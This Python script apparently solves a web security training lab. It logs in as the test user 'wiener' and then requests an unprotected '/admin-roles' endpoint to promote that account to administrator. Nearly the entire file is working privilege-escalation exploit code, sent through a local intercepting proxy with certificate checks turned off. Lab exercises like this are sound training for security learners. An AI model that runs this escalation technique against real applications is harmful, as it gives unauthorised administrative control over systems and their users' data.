import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(s,url):
	data={'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		upgrade_url=url+'/admin-roles?username=wiener&action=upgrade'
		res=s.get(upgrade_url,verify=False,proxies=proxies)
		if 'Admin panel' in res.text:
			print("[+] Wiener upgraded with administrator privileges")
		else:
			print("[-] Could not upgrade wiener")
			sys.exit(-1)
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)
